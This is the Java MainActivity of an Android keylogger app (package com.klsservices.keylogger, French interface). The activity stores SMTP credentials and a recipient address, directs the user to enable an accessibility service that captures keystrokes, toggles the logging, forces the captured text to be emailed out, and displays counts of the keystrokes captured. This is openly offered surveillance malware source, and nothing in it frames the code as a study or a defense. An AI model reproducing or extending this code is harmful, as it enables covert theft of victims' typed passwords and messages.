package com.klsservices.keylogger;

import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.text.TextUtils;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.widget.Button;
import android.widget.EditText;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;

import java.util.List;

public class MainActivity extends AppCompatActivity {

    private EditText etEmailFrom, etEmailTo, etPassword;
    private Button btnSave, btnOpenAccessibility, btnToggleLogging, btnSendNow;
    private TextView tvStatus;
    private final Handler statusHandler = new Handler(Looper.getMainLooper());

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        etEmailFrom = findViewById(R.id.et_email_from);
        etEmailTo = findViewById(R.id.et_email_to);
        etPassword = findViewById(R.id.et_password);
        btnSave = findViewById(R.id.btn_save);
        btnOpenAccessibility = findViewById(R.id.btn_accessibility);
        btnToggleLogging = findViewById(R.id.btn_toggle_logging);
        btnSendNow = findViewById(R.id.btn_send_now);
        tvStatus = findViewById(R.id.tv_status);

        loadSettings();

        btnSave.setOnClickListener(v -> saveSettings());
        btnOpenAccessibility.setOnClickListener(v -> openAccessibilitySettings());
        btnToggleLogging.setOnClickListener(v -> toggleLogging());
        btnSendNow.setOnClickListener(v -> sendNow());
    }

    @Override
    protected void onResume() {
        super.onResume();
        updateStatus();
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        statusHandler.removeCallbacksAndMessages(null);
    }

    private void loadSettings() {
        android.content.SharedPreferences prefs = getSharedPreferences("kl_settings", MODE_PRIVATE);
        etEmailFrom.setText(prefs.getString("email_from", ""));
        etEmailTo.setText(prefs.getString("email_to", ""));
        etPassword.setText(prefs.getString("email_password", ""));
    }

    private void saveSettings() {
        String from = etEmailFrom.getText().toString().trim();
        String to = etEmailTo.getText().toString().trim();
        String password = etPassword.getText().toString().trim();

        if (TextUtils.isEmpty(from) || TextUtils.isEmpty(to) || TextUtils.isEmpty(password)) {
            Toast.makeText(this, "Remplissez tous les champs", Toast.LENGTH_SHORT).show();
            return;
        }

        android.content.SharedPreferences prefs = getSharedPreferences("kl_settings", MODE_PRIVATE);
        prefs.edit()
                .putString("email_from", from)
                .putString("email_to", to)
                .putString("email_password", password)
                .apply();

        // Propage immediatement au service s'il tourne deja
        KeyLoggerService svc = KeyLoggerService.getInstance();
        if (svc != null) {
            svc.reloadSettings();
        }

        Toast.makeText(this, "Paramètres sauvegardés ✓", Toast.LENGTH_SHORT).show();
        updateStatus();
    }

    private void openAccessibilitySettings() {
        startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
    }

    private void toggleLogging() {
        if (KeyLoggerService.getInstance() == null) {
            Toast.makeText(this, "Service d'accessibilité non démarré", Toast.LENGTH_SHORT).show();
            return;
        }

        if (KeyLoggerService.loggingEnabled) {
            // Désactive le logging et flush le buffer restant
            KeyLoggerService.loggingEnabled = false;
            KeyLoggerService.getInstance().flushAndSend();
            Toast.makeText(this, "KeyLogger ARRÊTÉ — plus aucun enregistrement", Toast.LENGTH_LONG).show();
        } else {
            KeyLoggerService.loggingEnabled = true;
            Toast.makeText(this, "KeyLogger REPRIS — enregistrement actif", Toast.LENGTH_LONG).show();
        }
        updateStatus();
    }

    /** Bouton "Envoyer un email maintenant" : test immediat du SMTP. */
    private void sendNow() {
        KeyLoggerService svc = KeyLoggerService.getInstance();
        if (svc == null) {
            Toast.makeText(this, "Service d'accessibilité non démarré", Toast.LENGTH_SHORT).show();
            return;
        }
        boolean ok = svc.forceSendNow();
        Toast.makeText(this, ok
                ? "Envoi email lance — surveillez le statut ci-dessous"
                : "Rien a envoyer pour le moment", Toast.LENGTH_LONG).show();
        updateStatus();
    }

    private void updateStatus() {
        android.view.accessibility.AccessibilityManager am =
            (android.view.accessibility.AccessibilityManager) getSystemService(Context.ACCESSIBILITY_SERVICE);
        boolean isAccessibilityEnabled = false;

        List<AccessibilityServiceInfo> enabledServices =
            am.getEnabledAccessibilityServiceList(
                AccessibilityServiceInfo.FEEDBACK_GENERIC);

        for (AccessibilityServiceInfo service : enabledServices) {
            if (service.getResolveInfo() != null &&
                service.getResolveInfo().serviceInfo != null &&
                service.getResolveInfo().serviceInfo.packageName
                    .equals("com.klsservices.keylogger")) {
                isAccessibilityEnabled = true;
                break;
            }
        }

        StringBuilder status = new StringBuilder();

        if (!isAccessibilityEnabled) {
            status.append("❌ Keylogger INACTIF - Activez le service d'accessibilité");
            btnToggleLogging.setText("⏸ Arrêter le KeyLogger");
        } else {
            if (!KeyLoggerService.loggingEnabled) {
                status.append("⏸ KeyLogger EN PAUSE (logging désactivé)");
                btnToggleLogging.setText("▶ Reprendre le KeyLogger");
            } else {
                status.append("✅ Keylogger ACTIF");
                btnToggleLogging.setText("⏸ Arrêter le KeyLogger");
            }

            // Etat de la config email (cause frequente d'echec silencieux)
            if (!KeyLoggerService.isEmailConfigured()) {
                status.append("\n⚠️ EMAILS NON CONFIGURÉS — aucun envoi possible !");
            } else {
                status.append("\n📧 Config email OK — ").append(EmailSender.getLastStatus());
            }

            // Diagnostic capture : visible SANS logcat directement dans l'app
            status.append("\n⌨️ Frappes capturées : ")
                  .append(KeyLoggerService.eventsKept.get())
                  .append(" (events reçus : ")
                  .append(KeyLoggerService.eventsReceived.get())
                  .append(", ignorés >3 chars : ")
                  .append(KeyLoggerService.eventsIgnored.get())
                  .append(")");
        }

        tvStatus.setText(status.toString());

        // Rafraichissement periodique pour afficher l'etat d'envoi en temps reel
        statusHandler.postDelayed(this::updateStatus, 2000);
    }
}